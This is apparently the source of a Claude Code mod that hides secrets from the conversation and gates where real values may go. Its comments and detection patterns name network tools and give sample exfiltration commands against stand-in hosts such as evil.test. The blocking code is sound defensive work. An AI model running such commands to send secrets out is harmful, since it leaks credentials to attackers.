import type { Register, PromptContextBlock } from 'claude-code'
import { binaryScan, scrub, restore, restoreLiterals, valuesIn, lostIn, noteEarlier, isLiteral, ScanFailed, type MaskOptions, type Scan } from './vault.ts'
import { maskResult, walk } from './result.ts'

// redact for Claude Code: every text that enters the conversation goes
// through the redact binary first, and the real value behind a placeholder
// goes back into a tool that runs on this machine.
//
// The event wiring follows transcript-redactor by Ray Amjad (MIT,
// github.com/ray-amjad/claude-code-mods), with its detector swapped for redact.
//
// Every hook fails closed: a hook that throws is skipped by the engine, which
// for a redactor means the raw text goes through. So each has a `.catch` that
// withholds instead.

const SCAN_CAP = 16_000_000
const HINT = "Is `redact` on this session's PATH? Install it with `mise use -g github:Drewtopia/redact`, or set the mod's `binary` option to its full path."
// What failed, to end a message with. The PATH hint only helps when the
// binary was not found, not when it timed out, exited non-zero or the
// session's folder is gone.
const because = (err: unknown): string =>
  err instanceof ScanFailed ? `: ${err.message.replace(/\.+$/, '')}.${err.notFound ? ` ${HINT}` : ''}` : '.'
const NARROW = 'Narrow the output (head, grep, offset) and retry.'
const WITHHELD = `redact could not scan this result, so it was withheld. ${NARROW}`
// Less output cannot help a binary that does not run.
const BROKEN = 'Every result is withheld until redact is fixed, so do not retry: tell the person.'
const withheldBecause = (err: ScanFailed): string => `redact could not scan this result, so it was withheld${because(err)} ${err.tooMuch ? NARROW : BROKEN}`
const UNMAPPED = 'redact could not scan this result in full or map a hidden value back into it, so it was withheld. ' + NARROW
const BLOCK_WITHHELD = '[redact withheld this text: the scan failed]'

// Subagent answers hold placeholders the subagent used: they stay live.
const LIVE_TAG_TOOLS = new Set(['Agent', 'Task'])

// A shell command that writes into git history or posts to GitHub, GitLab or
// Azure DevOps never gets a real value, so a commit message or issue body
// cannot carry one off the machine (and one holding a placeholder is refused).
//
// This reads the command's text, not its meaning: a shell has too many ways to
// split, quote, alias or expand a word for a parser here to follow them all.
// So it fails closed. With quote and escape characters taken out, a command
// that names a tool anywhere and one of its publishing words anywhere (in
// either order) publishes: `git log --grep=commit` counts too.
// Each test is one pass over the text, so no command can make it slow.
// Each line: words that must all appear, the tool first.
const PUBLISH_WORDS: RegExp[][] = [
  ['git', 'commit|tag|notes|send-email'],
  ['gh', 'issue|pr|release|gist|discussion|api'],
  ['gh', 'repo', 'create|edit'],
  ['glab', 'issue|mr|release|snippet|api'],
  ['az', 'repos|boards|devops|pipelines|rest'],
].map(([tool, ...words]) => [
  // A tool's name on its own, or at the end of a path: `C:\Git\cmd\git.exe`.
  new RegExp(String.raw`(?:^|[^\w.-])${tool}(?:\.exe|\.cmd)?(?![\w.-])`, 'i'),
  ...words.map((w) => new RegExp(String.raw`(?:^|[^\w.-])(?:${w})(?![\w.-])`, 'i')),
])

function publishes(command: string): boolean {
  // Bash reads `gi\t`, `"g"it` and `$'git'` as git; PowerShell does the same
  // with a backtick. Removing those characters joins the word again, and
  // reading them as spaces keeps a Windows path's parts apart.
  const quotes = /["'`\\$]/g
  const forms = [command.replace(quotes, ''), command.replace(quotes, ' ')]
  return forms.some((text) => PUBLISH_WORDS.some((all) => all.every((re) => re.test(text))))
}

// Claude Code's shell tools, each with the characters that make a restored
// value run as code in it. PowerShell also reads @ , % as syntax, curly
// quotes as quotes and en/em dashes as a parameter's dash.
const SHELL_ACTIVE: Record<string, RegExp> = {
  Bash: /[\s$`"'\\;&|<>()*?[\]{}#~]|[\x00-\x1f\x7f]/,
  PowerShell: /[\s$`"'\\;&|<>()*?[\]{}#~@,%\u2013-\u2015\u2018-\u201f]|[\x00-\x1f\x7f]/,
}

// A `command` override can switch hiding off, and its glob's `*` matches
// anything, so `gh pr view 1 && git log` would turn it on for the git log too.
// The command is passed on only when every character is one that neither
// shell reads as a second command: no ; & | < > $ ` ( ) { } or new line.
const ONE_COMMAND = /^[\w .\/:=@%+,~'"#*?-]*$/
const overrideCommand = (command: unknown): string | undefined =>
  typeof command === 'string' && ONE_COMMAND.test(command) ? command : undefined

// Only these hosts may get a real value from a shell command (`restoreHosts`).
// A command that names a host anywhere a shell or a network tool reads one gets
// no real value unless every such host is listed. Like the publish check, this
// reads text: it stops `curl https://evil.test/?k=[…]` from a prompt
// injection, not a host built while the command runs.
const NETWORK_TOOL = new RegExp(
  String.raw`(?:^|[^\w.-])(?:curl|wget|nc|ncat|netcat|socat|telnet|ftp|tftp|lftp|sftp|scp|ssh|rsync|http|https|xh|aria2c|dig|nslookup|host|ping|traceroute|openssl|mail|sendmail|mutt|smbclient|docker|podman|npm|pip|invoke-webrequest|invoke-restmethod|iwr|irm|start-bitstransfer|test-netconnection|resolve-dnsname|send-mailmessage)(?:\.exe)?(?![\w.-])`,
  'i',
)
const URL = /\b[a-z][a-z0-9+.-]*:\/\/([^\s/?#"'`]*)\S*/gi
// Host names and every way to write an IPv4 address that a resolver takes:
// dotted (`1.1`, `1.2.3.4`), one integer (`16843009`) and hex (`0x01010101`).
const HOST = String.raw`(?:[a-z0-9-]+\.)+[a-z]{2,}|\d+(?:\.\d+){1,3}|\d{7,}|0x[0-9a-f]+(?:\.[0-9a-fx]+)*|localhost|\[[0-9a-f:.]+\]`
// Hosts a shell reaches with no network tool named: user@host (ssh, git
// remotes, mail), /dev/tcp/host in Bash, and \\host\share in PowerShell.
const ALWAYS_HOST = new RegExp(String.raw`[\w.+-]@(${HOST})|/dev/(?:tcp|udp)/([^/\s]+)|\\\\([^\\\s]+)\\`, 'gi')
// Every host-shaped part of the command, option values included
// (`-xproxy.test`, `--resolve a:443:host`), with or without a network tool:
// an interpreter reaches a host with no tool named (`node -e "…connect(80,'h')"`).
const ANY_HOST = new RegExp(String.raw`(?<![\w.])(${HOST})(?![\w-])([/:])?`, 'gi')
// A file name, unless a / or : after it makes it read as a host.
const FILE_EXT = /\.(?:json|ya?ml|toml|txt|md|csv|xml|html?|js|ts|mjs|py|sh|ps1|bat|cmd|exe|env|pem|key|crt|log|conf|ini|tar|gz|zip)$/i

type HostCheck = { unlisted: string[]; noHost: boolean }

const PLACEHOLDER_LABEL = 'redacted-value'

function hostOf(authority: string): string {
  const h = authority.slice(authority.lastIndexOf('@') + 1).toLowerCase()
  return h.startsWith('[') ? h.slice(0, h.indexOf(']') + 1) : h.replace(/:\d*$/, '')
}

// The hosts in `command` that are not on the list, and whether it runs a
// network tool without naming any host at all.
function checkHosts(command: string, allowed: string[]): HostCheck {
  const hosts = new Set<string>()
  let tool = false
  // A shell drops quotes and escapes (`c''url`, `cu\rl`, PowerShell's i`wr),
  // so the text is read as written, with them removed, and with them as spaces.
  // A placeholder reads as one host label: its hex (`[SECRET-12345678]`) is
  // not an address, but `[SECRET-…].evil.test` sends the value as a DNS name.
  // A name holding one is always a host, even one ending like a file (`.sh`).
  const bare = command.replace(/\[[A-Z][A-Z0-9-]*-[0-9a-f]{8}\]/g, PLACEHOLDER_LABEL)
  for (const text of [bare, bare.replace(/["'`\\]/g, ''), bare.replace(/["'`\\]/g, ' ')]) {
    for (const m of text.matchAll(URL)) if (m[1]) hosts.add(hostOf(m[1]))
    for (const m of text.matchAll(ALWAYS_HOST)) hosts.add(hostOf(m[1] ?? m[2] ?? m[3] ?? ''))
    for (const m of text.replace(URL, ' ').matchAll(ANY_HOST)) {
      if (m[1] && (m[2] || m[1].toLowerCase().includes(PLACEHOLDER_LABEL) || !FILE_EXT.test(m[1]))) hosts.add(hostOf(m[1]))
    }
    if (!NETWORK_TOOL.test(text)) continue
    tool = true
    // A host with no dot, as scp, ssh and nc take it: `box:/path`, `box:22`.
    for (const m of text.replace(URL, ' ').matchAll(/(?<![\w.:-])([a-z][a-z0-9-]*):(?:\/|\d+(?![\w-]))/gi)) hosts.add(m[1]!.toLowerCase())
    // And the first plain word after a tool whose first argument is a host.
    for (const m of text.matchAll(/(?:^|[^\w.-])(?:nc|ncat|netcat|telnet|ssh|ping|dig|nslookup|host|ftp|sftp|traceroute)(?:\.exe)?(?:\s+-\S+)*\s+([a-z][\w-]*)(?![\w.:@-])/gi)) hosts.add(m[1]!.toLowerCase())
  }
  hosts.delete('')
  const ok = (h: string) => allowed.some((a) => h === a || h.endsWith(`.${a}`))
  return { unlisted: [...hosts].filter((h) => !ok(h)), noHost: tool && hosts.size === 0 }
}

// The labels of the placeholders `find` picks out of a call. They go in a
// refusal, never the placeholders themselves.
function labelsIn(input: unknown, find: (s: string) => Iterable<string>): string[] {
  const labels = new Set<string>()
  walk(input, (s) => {
    for (const tag of find(s)) labels.add(tag.slice(1, -10))
    return s
  }, { incomplete: false })
  return [...labels]
}

// A placeholder this session made stands for its value only here. Sent on as
// text, in a commit, a PR body or another app's tool, it is saved where no
// session can read it back, so the call is refused instead.
const sessionLabels = (input: unknown): string[] => labelsIn(input, (s) => valuesIn(s).values())

// Notes the placeholders of a conversation this process did not start. The
// rows hold tool results, the API form what the engine injected; each has
// placeholders the other lacks.
let earlierRead: string | undefined
async function readEarlier($: any): Promise<void> {
  earlierRead = await $.session.id().catch(() => undefined)
  try {
    for (const rows of [await $.session.messages(), await $.session.messages({ as: 'api' })]) {
      if (!Array.isArray(rows)) throw new Error('no messages')
      noteEarlier(JSON.stringify(rows))
    }
  } catch {
    try { $.ui.toast('redact: could not read the conversation so far. An earlier placeholder in it may be written to a file as text, so have Claude read its source again first.') } catch {}
  }
}

const MEDIA_FILE =/\.(?:png|jpe?g|gif|webp|bmp|tiff?|heic|pdf)$/i

type Budget = { budget: { remainingMs: number } }

const countHidden = (tags: Set<string>): number => [...tags].filter((t) => !isLiteral(t)).length

// release-please bumps this with plugin.json. The rules live in the binary and
// the hook logic here, so a fix can need both, and a mismatch is worth saying.
export const MOD_VERSION = '0.4.1' // x-release-please-version
let versionChecked = false

async function checkVersion($: any, binary: string): Promise<void> {
  versionChecked = true
  try {
    const r = await $.process.run([binary, '--version'], { timeoutMs: 1000 })
    const v = /\d+\.\d+\.\d+/.exec(r.stdout)?.[0]
    if (v && v !== MOD_VERSION) $.ui.toast(`redact: the mod is ${MOD_VERSION} but the binary is ${v}. A fix can need both, so update the older one (binary: \`mise up github:Drewtopia/redact\`).`)
  } catch {}
}

// The status line. A mod that is off shows none, so one that is on always
// says so, and a failing one says why. Claude Code puts `redact:` in front.
const ON = 'on'
const UNTESTED = `${ON}, but not yet confirmed to hide a test password`
// What it says while scans work. Only a self-test that finished may say plain
// `on`: a scan that works does not show that passwords are hidden.
let working = UNTESTED
let shown: string | undefined
function showStatus($: any, text: string): void {
  if (text === shown) return
  shown = text
  try { $.ui.status(text) } catch {}
}

// One small scan at session start, so a binary that cannot run shows before
// the first prompt. One that did not finish runs again with a later prompt.
// The password is made up, and never enters the vault.
const SELF_TEST = `password: ${'self-test-' + 'Zq8v42'}`
async function selfTest($: any, next: Budget, binary: string): Promise<void> {
  // A slow binary must not hold the session up.
  const budget = { remainingMs: Math.min(next.budget.remainingMs, 3000) }
  try {
    const [found] = await scanner($, { budget }, binary)([SELF_TEST])
    working = found?.length ? ON : `${ON}, but it did not hide a test password (is the credentials pack off?)`
    showStatus($, working)
  } catch (err) {
    // Out of time says nothing about whether the binary works.
    showStatus($, err instanceof ScanFailed && !err.tooMuch ? `FAILING: ${err.message}` : working)
  }
}

let warned = false
// The full path locate found after the bare name failed, used from then on.
let located: string | undefined

// The binary as a scan, inside the hook's time budget.
function scanner($: any, next: Budget, binary: string, command?: string): Scan {
  return async (texts) => {
    if (texts.some((t) => t.length > SCAN_CAP)) throw new Error('redact: text too large to scan')
    const timeoutMs = next.budget.remainingMs - 300
    if (timeoutMs < 200) throw new Error('redact: out of time')
    const spans = await binaryScan($, {
      binary: located ?? binary,
      command,
      timeoutMs,
      onLocated: (path) => {
        located = path
      },
      onBroken: (why, notFound, tooMuch) => {
        // One scan too big for a binary that runs is not a failing binary.
        if (!tooMuch) showStatus($, `FAILING: ${why}`)
        if (warned) return
        warned = true
        try { $.ui.toast(`redact: ${why}. Withholding text until it runs.${notFound ? ` ${HINT}` : ''}`) } catch {}
      },
    })(texts)
    if (shown !== undefined) showStatus($, working)
    // Once a session, after a scan worked, so a slow or old binary never blocks one.
    if (!versionChecked) await checkVersion($, located ?? binary)
    return spans
  }
}

// Masks `texts` in one run of the binary.
async function run($: any, next: Budget, binary: string, texts: string[], mask: MaskOptions = {}, command?: string) {
  return scrub(scanner($, next, binary, command), texts, mask)
}

// `restoreTools`: comma-separated tool names, where `*` matches any run of
// characters and a leading `!` excludes. An exclusion wins over any include.
function toolMatcher(list: string): (tool: string) => boolean {
  const include: RegExp[] = []
  const exclude: RegExp[] = []
  for (const raw of list.split(',')) {
    const entry = raw.trim()
    const excluded = entry.startsWith('!')
    const name = (excluded ? entry.slice(1) : entry).trim()
    if (!name) continue
    const escapedParts = name.split('*').map((s) => s.replace(/[\\^$.|?+()[\]{}]/g, '\\$&'))
    ;(excluded ? exclude : include).push(new RegExp(`^${escapedParts.join('.*')}$`, 's'))
  }
  return (tool) => include.some((r) => r.test(tool)) && !exclude.some((r) => r.test(tool))
}

export const register: Register = (on, options) => {
  const opts = options as Record<string, unknown>
  const binary = String(opts.binary || 'redact')
  const notify = opts.notify !== false && opts.notify !== 'false'
  const getsRealValues = toolMatcher(String(opts.restoreTools ?? 'Bash,PowerShell,Write,Edit,MultiEdit,NotebookEdit,Read,Glob,Grep'))
  const restoreHosts = String(opts.restoreHosts ?? '')
    .split(',')
    .map((s) => s.trim().toLowerCase().replace(/^\*?\./, ''))
    .filter(Boolean)

  // 0. A resumed conversation, or this mod reloaded inside one: the values
  //    behind its placeholders are gone, so a tool call holding one is refused.
  //    Then the self-test, for the status line.
  on('session.start', async ($, e, next) => {
    await readEarlier($)
    await selfTest($, next, binary)
    return next(e)
  }).catch(($, e, next) => next(e))

  // 1. What the person types, and context a hook above attached to it.
  on('prompt.submit', async ($, e, next) => {
    // `/resume` swapped the conversation inside this process. The session.load
    // event would say so sooner, but a Claude Code without it refuses the mod.
    const id = await $.session.id().catch(() => undefined)
    if (id !== undefined && id !== earlierRead) await readEarlier($)
    const context = e.context ?? []
    // Here, not in the hook's .catch: what reaches that is a message, not the error.
    const scanned = await run($, next, binary, [e.text, ...context]).catch((err: unknown) => ({
      drop: `redact failed to scan this prompt, so it was not sent${because(err)}`,
    }))
    if ('drop' in scanned) return scanned
    // The scan worked, so a self-test that has not finished yet can now.
    if (shown !== undefined && working === UNTESTED) await selfTest($, next, binary)
    const { masked, tags } = scanned
    if (tags.size === 0) return next(e)
    const n = countHidden(tags)
    if (n > 0 && notify) $.ui.toast(`redact: hid ${n} value(s) from the prompt`)
    return next({ ...e, text: masked[0] ?? '', ...(e.context ? { context: masked.slice(1) } : {}) })
  }).catch(($, e, next) => (next.called ? next(e) : { drop: 'redact failed to scan this prompt, so it was not sent.' }))

  // 2. Every tool call. In: a placeholder becomes its real value, only for a
  //    tool that runs on this machine. Out: result, text and context.
  on('tool.call', async ($, e, next) => {
    const lost = labelsIn({ ...e }, lostIn)
    if (lost.length > 0) {
      return { deny: `redact: this call holds a placeholder (${lost.join(', ')}) from before this session was resumed. The value behind it is no longer known, so the call was not run: it would have put placeholder text where the value belongs. Read the file or run the command that showed it again, and use what that result shows. If the person typed the value, ask for it again.` }
    }
    const command = e.tool in SHELL_ACTIVE ? (e as { command?: unknown }).command : undefined
    const isPublish = typeof command === 'string' && publishes(command)
    const isLocal = getsRealValues(e.tool) && !isPublish
    const outgoing = isPublish ? command : e.tool.startsWith('mcp__') && !isLocal ? { ...e } : undefined
    const labels = outgoing === undefined ? [] : sessionLabels(outgoing)
    if (labels.length > 0) {
      const fix = isPublish
        ? 'Leave the value out, or describe it in words.'
        : 'Leave the value out, or describe it in words. If this tool runs on this machine, the person can add it to restoreTools in the mod\'s settings.'
      return { deny: `redact: this call holds a placeholder (${labels.join(', ')}) that only this session can read. Sent on, it would be saved as placeholder text, so the call was not run. ${fix}` }
    }
    // Real values this call was handed: whatever the tool prints of them
    // comes back hidden, even bare and short, where no rule would fire.
    const handed = new Set<string>()
    const putBack = isLocal ? (s: string) => restore(s, (v) => handed.add(v)) : outgoing !== undefined ? restoreLiterals : undefined
    const input = putBack ? (walk({ ...e }, putBack, { incomplete: false }) as typeof e) : e
    const active = SHELL_ACTIVE[e.tool]
    if (active && [...handed].some((v) => active.test(v))) {
      return {
        deny: 'redact: a value in this command holds shell characters, so it was not put into the shell, where it could run as code. Write it to a file with the Write tool and have the command read that file instead.',
      }
    }
    if (active && handed.size > 0 && typeof command === 'string') {
      const { unlisted, noHost } = checkHosts(command, restoreHosts)
      if (noHost) {
        return { deny: 'redact: this command runs a network tool but names no host the redact mod can read, so it was not given a real value. Name the URL in full (https://host/...).' }
      }
      if (unlisted.length > 0) {
        return {
          deny: `redact: this command would send a real value to ${unlisted.join(', ')}, which is not on the redact mod's restoreHosts list, so it was not run. If the person trusts the host, they can add it to restoreHosts in the mod's settings.`,
        }
      }
    }
    const r = await next(input)
    const scanCommand = overrideCommand(command)
    if (r.deny !== undefined) {
      // A refusal from beneath may quote the input it refused, real values and all.
      const d = await run($, next, binary, [r.deny], { handed, escape: true }, scanCommand).catch((err: unknown) => {
        if (err instanceof ScanFailed) return { deny: withheldBecause(err) }
        throw err
      })
      if ('deny' in d) return d
      return d.tags.size === 0 ? r : { deny: d.masked[0] ?? WITHHELD }
    }

    const m = await maskResult(scanner($, next, binary, scanCommand), r, { handed, escape: !LIVE_TAG_TOOLS.has(e.tool) })
      .catch((err) => ({ withhold: err instanceof ScanFailed ? withheldBecause(err) : UNMAPPED }))
    if ('withhold' in m) return { deny: m.withhold }
    if (m.tags.size === 0) return r
    const n = countHidden(m.tags)
    if (notify && n > 0) $.ui.notice(e.tool_use_id, `redact: hid ${n} value(s)`)
    // An errored result holds the error text where the tool's output object
    // goes, so core refuses it back as a result; the masked error is sent as
    // a refusal, which the model reads as the tool's error.
    if (r.isError) return { deny: m.error ?? WITHHELD }
    return { result: m.result, ...(m.context ? { context: m.context } : {}) } as typeof r
  // A refusal, never a result: a string where the tool's output object goes
  // breaks its shape.
  }).catch(() => ({ deny: WITHHELD }))

  // 3. The blocks on the first message: CLAUDE.md and the engine's context.
  on('prompt.context', async ($, e, next) => {
    const r = await next(e)
    const { masked, tags } = await run($, next, binary, r.blocks.map((b) => b.text))
    if (tags.size === 0) return r
    // The raw files behind a rewritten CLAUDE.md would carry the value on to
    // the hooks above, so they are left out once any block changed.
    const blocks: PromptContextBlock[] = r.blocks.map((b, i) => ({ ...b, text: masked[i] ?? BLOCK_WITHHELD }))
    return { blocks }
  }).catch(async ($, e, next) => {
    const r = await next(e)
    return { blocks: r.blocks.map((b) => ({ ...b, text: BLOCK_WITHHELD })) }
  })

  // 4. What the engine injects after the first message: an @-file, a diff of
  //    a file that changed on disk, a nested CLAUDE.md, a hook's context.
  on('prompt.attachment', async ($, e, next) => {
    const r = await next(e)
    if (r.text == null) return r
    // File text: a placeholder in it stands for its own text, never the value.
    const escape = e.type === 'file' || e.type === 'edited_text_file'
    const { masked, tags } = await run($, next, binary, [r.text], { escape })
    return tags.size === 0 ? r : { text: masked[0] ?? BLOCK_WITHHELD }
  }).catch(() => ({ text: BLOCK_WITHHELD }))

  // 5. A file named with @ is read with no tool call, and its raw text is
  //    stored in the transcript whatever the model is shown. So a file that
  //    holds anything to hide is refused before it is read; the Read tool's
  //    result is scrubbed, so the model is pointed there.
  on('prompt.mention', async ($, e, next) => {
    if (MEDIA_FILE.test(e.path)) return next(e)
    let text: string
    try {
      text = await $.fs.read(e.path)
    } catch {
      if (!(await $.fs.exists(e.path))) return next(e)
      return { deny: 'redact: could not check this file; ask Claude to Read it instead' }
    }
    // UTF-16 text reads as UTF-8 with a NUL beside each ASCII character.
    const { tags } = await run($, next, binary, [text.replaceAll('\u0000', '')])
    if (tags.size > 0) return { deny: 'redact: this file holds something to hide; ask Claude to Read it instead, so those parts come back as placeholders' }
    return next(e)
  }).catch(($, e, next) => (next.called ? next(e) : { deny: 'redact: could not check this file' }))

  // 6. A subagent's task: a second layer for a value that reached the prompt
  //    some other way. A workflow agent's prompt can only be refused.
  on('agent.spawn', async ($, e, next) => {
    const { masked, tags } = await run($, next, binary, [e.prompt, e.description])
    if (tags.size === 0) return next(e)
    if (e.workflow) return { deny: "redact: this workflow agent's prompt holds something to hide, and a workflow prompt cannot be rewritten. Pass the value by a file or an env var instead." }
    return next({ ...e, prompt: masked[0] ?? '', description: masked[1] ?? '' })
  }).catch(($, e, next) => (next.called ? next(e) : { deny: 'redact failed to scan this task, so the subagent was not started.' }))
}
